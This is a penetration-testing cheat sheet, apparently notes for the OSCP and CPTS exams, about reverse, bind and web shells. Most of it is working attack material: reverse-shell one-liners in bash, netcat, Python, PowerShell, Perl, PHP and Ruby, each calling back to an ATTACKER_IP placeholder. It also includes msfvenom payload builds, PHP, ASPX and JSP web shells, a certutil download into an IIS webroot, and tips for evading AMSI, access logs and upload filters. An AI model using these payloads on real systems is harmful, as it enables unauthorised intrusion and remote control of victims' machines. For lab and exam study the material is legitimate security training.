# Shells — Reverse Shells, Bind Shells, Web Shells

Related: [[post_exploitation]] (stabilising in depth) · [[metasploit_msfvenom]] (generating payloads) · [[file_transfers]]

> **📚 Sources to keep open**
> 
> - InternalAllTheThings — [Reverse Shell Cheatsheet](https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/) — one-liners for nearly every language and tool (awk, Lua, Go, Java, Groovy, socat, OpenSSL…), plus TTY-spawn tricks. Use it when the target lacks bash, nc and Python.
> - [revshells.com](https://www.revshells.com/) — fills your IP/port into the same kind of one-liners, with encoding options.

## Contents

- [[#Before You Fire Anything|Before You Fire Anything]] (the 90%-of-failures checklist)
- [[#Concepts|Concepts]] — [[#Reverse vs Bind|reverse vs bind]] · [[#Staged vs Stageless (msfvenom payloads)|staged vs stageless]] · [[#Cert scope — OSCP vs CPTS|cert scope]]
- [[#Listeners|Listeners]]
- [[#Reverse Shell One-Liners|Reverse Shell One-Liners]] — [[#Bash|bash]] · [[#Netcat|nc]] · [[#Python|python]] · [[#PowerShell (Windows)|powershell]] · [[#Perl / PHP / Ruby|perl/php/ruby]]
- [[#msfvenom — Quick Payloads|msfvenom — Quick Payloads]]
- [[#Writing a Payload File Cleanly (no quoting hell)|Writing a Payload File Cleanly]]
- [[#Web Shells|Web Shells]] — [[#PHP|PHP]] · [[#ASPX (IIS / .NET)|ASPX]] · [[#JSP (Tomcat / Java)|JSP]] · [[#Upgrading a Web Shell to a Reverse Shell|upgrade to revshell]]
- [[#Shell Stabilisation — Quick Reference|Shell Stabilisation]]
- [[#Troubleshooting|Troubleshooting]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

---

## Before You Fire Anything

Four things cause almost every "it won't connect / returns 0 / nothing lands":

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ip addr show tun0        # 1. YOUR IP = the VPN tun0 address (10.10.x.x / 10.x on HTB/THM)
nc -lvnp 4444            # 2. LISTENER FIRST, every time — before you trigger anything
```

1. **Right interpreter.** Check what exists before choosing a one-liner:
    
    ```bash
    # ── TARGET MACHINE ──
    which bash sh nc ncat python3 python perl php ruby socat 2>/dev/null
    ```
    

> **In a file → `<?php … ?>`. On the command line → `php -r '…'` / `bash -c '…'`.** Pasting the CLI form (`php -r '...'`) into an uploaded file just prints it — the server needs the `<?php ?>` tags to execute. This cuts both ways for every language.

---

## Concepts

### Reverse vs Bind

|Type|Who connects|When to use|
|---|---|---|
|**Reverse shell**|Target connects back to you|Default — works through NAT and most firewalls (outbound is rarely blocked)|
|**Bind shell**|You connect to the target|Target can't make outbound connections, but you can reach a port on it|
|**Web shell**|You send commands over HTTP|You can write a file the web server executes; good stepping stone to a reverse shell|

### Staged vs Stageless (msfvenom payloads)

|Type|How it works|Catch with|
|---|---|---|
|**Stageless** (`shell_reverse_tcp`)|Whole payload in one file|`nc -lvnp <port>` or `multi/handler`|
|**Staged** (`shell/reverse_tcp`)|Small stager fetches the rest from your listener|`multi/handler` only — netcat can't serve the stage|

> **Spot the difference by the slash:** `windows/x64/shell_reverse_tcp` (underscore) = stageless; `windows/x64/shell/reverse_tcp` (slash) = staged. Prefer **stageless + netcat** — it keeps you off Metasploit (⚠️ OSCP: one-use limit).

### Cert scope — OSCP vs CPTS

||OSCP|CPTS|
|---|---|---|
|**Metasploit / Meterpreter**|**One machine only** in the exam — spend it wisely; do everything else with manual shells (nc/socat/one-liners)|No such limit — use it freely, but know the manual route anyway|
|**msfvenom**|Allowed and unlimited (it's not "using Metasploit to exploit") — generate stageless payloads, catch with `nc`|Allowed|
|**Auto-exploit scanners**|No Nessus/OpenVAS/sqlmap `--os-shell` auto-chains|Fewer restrictions, but document every step|
|**Emphasis**|Manual, repeatable, screenshot each step for the report|Chaining, pivoting, AD — shells often ride through a SOCKS proxy (see [[pivoting]])|

> Through a **pivot / SOCKS proxy** (common on CPTS) a reverse shell back to your box may not route — the target can't reach your `tun0`. Either catch it on the pivot host, or use a **bind shell** and connect through the proxy with `proxychains`.

---

## Listeners

Always start the listener **before** triggering the payload.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 4444                 # stageless shells
rlwrap nc -lvnp 4444          # + arrow keys/history (great for Windows shells)
pwncat-cs -lp 4444            # Linux: auto-upgrades to a full TTY

# Metasploit multi/handler — staged payloads / Meterpreter
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD <exact payload>; set LHOST tun0; set LPORT 4444; run -j"
```

> Ports below 1024 need `sudo`. If 4444 never connects, try **80 / 443 / 8080** — egress filtering usually allows web ports.

---

## Reverse Shell One-Liners

Replace `ATTACKER_IP` (your **tun0** IP) and `4444`. If one fails, try the next — what's installed varies. Quick check: `which bash nc ncat python3 python perl php ruby socat`.

### Bash

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Wrapped — use this whenever the command is run by `sh`, cron, a web app, or anything not bash:
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

> `/dev/tcp` is a **bash** feature. On Debian/Ubuntu `/bin/sh` is **dash**, which doesn't have it — so the bare version fails whenever something else runs your command through `sh` (PHP `system()`, cron, most web apps). The `bash -c '…'` wrapper fixes that. **When in doubt, always wrap.**

### Netcat

```bash
# With -e (ncat / traditional netcat)
nc -e /bin/bash ATTACKER_IP 4444

# Without -e (OpenBSD netcat — most modern distros) — a named pipe stands in for -e
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER_IP 4444 > /tmp/f

# Bind shell (target listens, you connect with: nc <target_ip> 8080)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp 8080 > /tmp/f
```

> **How the mkfifo shell works:** `/tmp/f` is a pipe. Whatever arrives from your nc is written into it, `cat` feeds it to `/bin/sh`, and the shell's output goes back out through nc — a loop that recreates `-e`. **`nc -e` is stripped from most modern netcat**, so this is usually the one you need; `nc -h` tells you which variant you have.

### Python

```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'
# Python 2: same with `python`
```

> Prefer this when Python's present — it spawns a **PTY**, so the shell is half-stabilised from the start.

### PowerShell (Windows)

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

> **Defender/AMSI often blocks this exact string.** Alternatives: upload `nc.exe` and run `nc.exe ATTACKER_IP 4444 -e cmd`, or use an msfvenom `shell_reverse_tcp` `.exe`. For passing it through a web shell, base64-encode it for `-EncodedCommand` (UTF-16LE): `echo -n '<ps one-liner>' | iconv -t UTF-16LE | base64 -w0` → `powershell -enc <b64>`.

### Windows — nc.exe

```powershell
C:\Windows\Temp\nc.exe ATTACKER_IP 4444 -e cmd.exe
```

### Perl / PHP / Ruby

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP","4444");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

> **The PHP `<&3 >&3 2>&3` one-liner is the flaky one** — it assumes the socket is file descriptor 3. If it connects then dies instantly (looks like "returns 0"), the fd isn't 3. Fixes, in order: (1) you already have a webshell → **don't use this at all**, fire the bash payload through `?cmd=` instead (see [[#Upgrading a Web Shell to a Reverse Shell]]); (2) use the proc_open form: `php -r '$s=fsockopen("ATTACKER_IP",4444);$p=proc_open("/bin/sh -i",array(0=>$s,1=>$s,2=>$s),$pipes);'`; (3) try fd 4 or 5. Remember: this is the **CLI** form — in an uploaded file it must be `<?php … ?>`.

### Choosing the Right One

|Situation|Use|
|---|---|
|Linux, bash present|`bash -c 'bash -i >& /dev/tcp/…'`|
|Linux, nc without `-e`|mkfifo + nc|
|Python on target|Python one-liner (spawns a PTY — more stable)|
|Already have a webshell / RCE|bash payload through `?cmd=` with `--data-urlencode` (not a PHP revshell file)|
|Windows|`nc.exe -e cmd` → PowerShell one-liner → msfvenom exe|
|Lots of options|[revshells.com](https://www.revshells.com/) generates all of these for your IP/port|

---

## msfvenom — Quick Payloads

When a one-liner won't fit (no interpreter, you need a binary/ASPX/WAR, or an upload wants a real file). All **stageless** so plain `nc -lvnp 4444` catches them — this is msfvenom, **not** "using Metasploit to exploit", so it's fine for OSCP. `LHOST` accepts the literal interface name `tun0`.

```bash
# ── ATTACKER MACHINE ── (LHOST = your tun0 IP, or literally tun0)
# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f elf -o shell.elf
# Windows EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f exe -o shell.exe
# ASPX (IIS)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=tun0 LPORT=4444 -f aspx -o shell.aspx
# WAR (Tomcat manager upload)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=tun0 LPORT=4444 -f war -o shell.war
# PHP (raw; prepend "<?php " if the file isn't already wrapped)
msfvenom -p php/reverse_php LHOST=tun0 LPORT=4444 -f raw -o shell.php
```

```bash
# ── Catch it ──
nc -lvnp 4444                 # stageless (the payloads above)
# staged payload instead (shell/reverse_tcp)? → multi/handler only
```

> **32-bit target?** Swap `x64` → `x86` (or drop the arch). A 64-bit payload won't run on a 32-bit host.

---

## Writing a Payload File Cleanly (no quoting hell)

Reverse-shell files are full of `"`, `'` and `>&`, which wreck `echo`. Don't fight it:

```bash
# ── best: heredoc with a QUOTED terminator (everything literal, no expansion) ──
cat > shell.phtml <<'EOF'
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"); ?>
EOF

# ── or skip quoting entirely ──
nano shell.phtml        # paste, Ctrl+O, Enter, Ctrl+X

# ── verify before uploading ──
cat shell.phtml         # must start <?php and end ?>, quotes intact
```

> `<<'EOF'` (quoted) = literal; `<<EOF` (unquoted) would try to expand `$` and backticks and mangle the payload. The interactive heredoc shows a `>` continuation prompt per line — that's bash waiting, not something you type.

---

## Web Shells

A web shell is a server-side script that runs commands sent over HTTP. Use it when you can **write a file the web server will execute** — through a file upload, or because you already have command execution and want something persistent.

**Workflow:** get a script into the webroot → request it with a command → upgrade to a reverse shell.

### Writing a Shell to the Webroot (from blind RCE)

If an exploit gives you **command execution without output** (or a clunky one-shot), write a web shell into the webroot so you can run commands — and see their output — through the browser.

**Step 1 — find the webroot.** Defaults:

|Web server|Default webroot|
|---|---|
|Apache (Debian/Ubuntu)|`/var/www/html/`|
|Nginx (Debian/Ubuntu package)|`/var/www/html/`|
|Nginx (RHEL/CentOS package)|`/usr/share/nginx/html/`|
|Nginx (compiled from source)|`/usr/local/nginx/html/`|
|IIS|`C:\inetpub\wwwroot\`|
|XAMPP|`C:\xampp\htdocs\` (Linux: `/opt/lampp/htdocs/`)|

Defaults are only a starting guess — the real one is in the server config:

```bash
# ── TARGET MACHINE (via your RCE) ─────────────────────────────
grep -ri "DocumentRoot" /etc/apache2/ /etc/httpd/ 2>/dev/null
grep -ri "root " /etc/nginx/sites-enabled/ /etc/nginx/nginx.conf 2>/dev/null
```

**Step 2 — write the shell.** Match the language the server runs (PHP on Apache/Nginx, ASPX on IIS).

```bash
# ── TARGET MACHINE (Linux, via your RCE) ──────────────────────
echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php
```

```powershell
# ── TARGET MACHINE (Windows/IIS, via your RCE) — download an ASPX shell into the webroot
certutil -urlcache -split -f http://ATTACKER_IP:8000/shell.aspx C:\inetpub\wwwroot\shell.aspx
```

**Step 3 — use it.**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
curl "http://TARGET_IP/shell.php?cmd=id"
```

> **Can't write there?** The web server user (`www-data`, `apache`, `IIS APPPOOL\…`) may not own the webroot. Try a writable subfolder (`uploads/`, `images/`, `cache/`) — find one with `find /var/www -writable -type d 2>/dev/null`.

### Pre-built Web Shells on Kali

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ls /usr/share/webshells/            # php, asp, aspx, jsp, perl…
cp /usr/share/webshells/php/php-reverse-shell.php .     # PentestMonkey — edit $ip and $port
```

> PentestMonkey's `php-reverse-shell.php` uses `proc_open` with proper stream handling — far more reliable than the fd-3 `exec("/bin/sh -i <&3…")` one-liner. Rename to a bypass extension (`.phtml`/`.php5`) if the upload filter blocks `.php`.

### PHP

```php
<?php system($_REQUEST["cmd"]); ?>
```

`$_REQUEST` accepts the parameter from GET **or** POST. Wrap the output in `<pre>` for readable formatting in a browser:

```php
<?php echo "<pre>" . shell_exec($_REQUEST["cmd"]) . "</pre>"; ?>
```

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
curl "http://TARGET_IP/uploads/shell.php?cmd=id"
curl -X POST -d "cmd=id" http://TARGET_IP/uploads/shell.php    # POST keeps the command out of access logs
```

> **On a real engagement**, add a check so only you can use it (e.g. require a secret parameter), and delete it afterwards — an open web shell left behind is a vulnerability you created. Note it in your report.

### ASPX (IIS / .NET)

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
if (Request["cmd"] != null) {
    Process p = new Process();
    p.StartInfo.FileName = "cmd.exe";
    p.StartInfo.Arguments = "/c " + Request["cmd"];
    p.StartInfo.UseShellExecute = false;
    p.StartInfo.RedirectStandardOutput = true;
    p.Start();
    Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
}
%>
```

### JSP (Tomcat / Java)

```jsp
<%@ page import="java.io.*" %>
<%
String cmd = request.getParameter("cmd");
if (cmd != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String line; out.println("<pre>");
    while ((line = r.readLine()) != null) { out.println(line); }
    out.println("</pre>");
}
%>
```

> On Tomcat, JSP shells are usually deployed as a `.war` through the manager app (`msfvenom -f war`, or zip the JSP into a war).

### Upgrading a Web Shell to a Reverse Shell

Web shells are one-command-at-a-time and leave obvious log entries. Use them to launch a real shell, then work there. **This is the move once `?cmd=id` works — don't bother uploading a PHP reverse-shell file.**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -lvnp 4444

# Let curl URL-encode the payload for you (-G puts --data-urlencode into the query string)
curl -G "http://TARGET_IP/shell.php" --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'"
```

> **Why encoding matters:** spaces, `&`, `>` and `|` all have meaning in a URL. Pasting the raw payload into a browser or a plain `curl "…?cmd=…"` breaks it. `--data-urlencode` (or Burp's encoder) handles it for you. No leading `;` is needed here — a webshell runs your string directly, with no prior command to break out of.

---

## Shell Stabilisation — Quick Reference

The full walkthrough (and why each step matters) is in [[post_exploitation]] §1. **Do this before `sudo -l` / `su`** — they need a real TTY, and "Authentication failure" with a correct password usually means you skipped it.

```bash
# TARGET:     python3 -c 'import pty; pty.spawn("/bin/bash")'
# TARGET:     Ctrl+Z
# ATTACKER:   stty raw -echo; fg
# TARGET:     export TERM=xterm; stty rows <r> columns <c>      # get r/c from `stty size` on your box
```

**socat — fully stable TTY** (needs socat on the target — transfer a static binary if missing):

```bash
# ── ATTACKER MACHINE ──
socat file:`tty`,raw,echo=0 tcp-listen:4444
# ── TARGET MACHINE ──
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444
```

**Windows:** `rlwrap nc -lvnp 4444` on your side; ConPtyShell for a true interactive console.

**Shell → Meterpreter** (⚠️ OSCP: one-use Metasploit): `use post/multi/manage/shell_to_meterpreter` → `set SESSION <id>` → `run`.

---

## Troubleshooting

|Symptom|Likely cause|Fix|
|---|---|---|
|Listener shows nothing at all|Payload aimed at the wrong IP (target's subnet / your `eth0`)|`ip addr show tun0` → use that IP|
|Connects then dies instantly / "returns 0"|`sh` ran a bash-only `/dev/tcp` payload, **or** PHP fd-3 socket wasn't 3|Wrap: `bash -c '…'`; for PHP use the `proc_open` form or a webshell pivot|
|`bash: /dev/tcp/…: No such file`|`/bin/sh` is dash, not bash|`bash -c 'bash -i >& /dev/tcp/…'`|
|Payload through `?cmd=` does nothing / partial|URL not encoded (`&`,space,`>&` eaten)|`curl -G … --data-urlencode "cmd=…"`|
|Uploaded file prints as text instead of running|CLI form in a file, or wrong extension|File needs `<?php … ?>`; use `.phtml`/`.php5` if `.php` blocked|
|`nc -e` → `invalid option -- 'e'`|OpenBSD netcat (no `-e`)|mkfifo + nc one-liner|
|Nothing connects on 4444, other ports fine|Egress filtering|Listen on **443 / 80 / 8080**|
|Shell is dumb (no tab, Ctrl-C kills it)|Not a real TTY yet|Stabilise (section above)|
|`sudo -l`/`su` says auth failure with right password|No TTY|Stabilise first|
|Windows one-liner silently fails|Defender/AMSI blocked it|`nc.exe -e cmd`, msfvenom `.exe`, or `-EncodedCommand`|
|Reverse shell won't route (pivot/CPTS)|Target can't reach your `tun0` through the proxy|Bind shell + `proxychains`, or catch on the pivot host|

---

## Exam Tips (CPTS / OSCP)

- **Your IP is `tun0`** — not the target's subnet, not `eth0`. The single most common reason a shell never lands.
- **Listener first, every time.**
- **`bash -c '…'` wrapper by default** — the bare `/dev/tcp` one-liner dies whenever `sh` (dash) runs it.
- **OpenBSD nc has no `-e`** — use mkfifo. `nc -h` tells you which variant you have.
- **Already have a webshell? Pivot straight to a reverse shell** through `?cmd=` with `--data-urlencode` — don't fiddle with PHP reverse-shell files.
- **In a file `<?php ?>`, on the CLI `php -r`** — never paste one into the other.
- **Port 4444 blocked? Try 443 / 80.**
- **Find the real webroot in the server config** before writing a shell — defaults vary by distro and install method.
- **Stageless + netcat (and msfvenom is fine)** keeps your one Metasploit use for when you truly need it (OSCP).
- **Stabilise before `sudo -l`/`su`** — they need a real TTY.
- **CPTS pivots:** a reverse shell may not route back through a SOCKS proxy — think bind shell + `proxychains`, or catch on the pivot.
- **Track every shell/file you drop** — remove them at the end and list them in the report.
- **Target has an unusual interpreter?** Search the InternalAllTheThings reverse shell cheatsheet for it before giving up.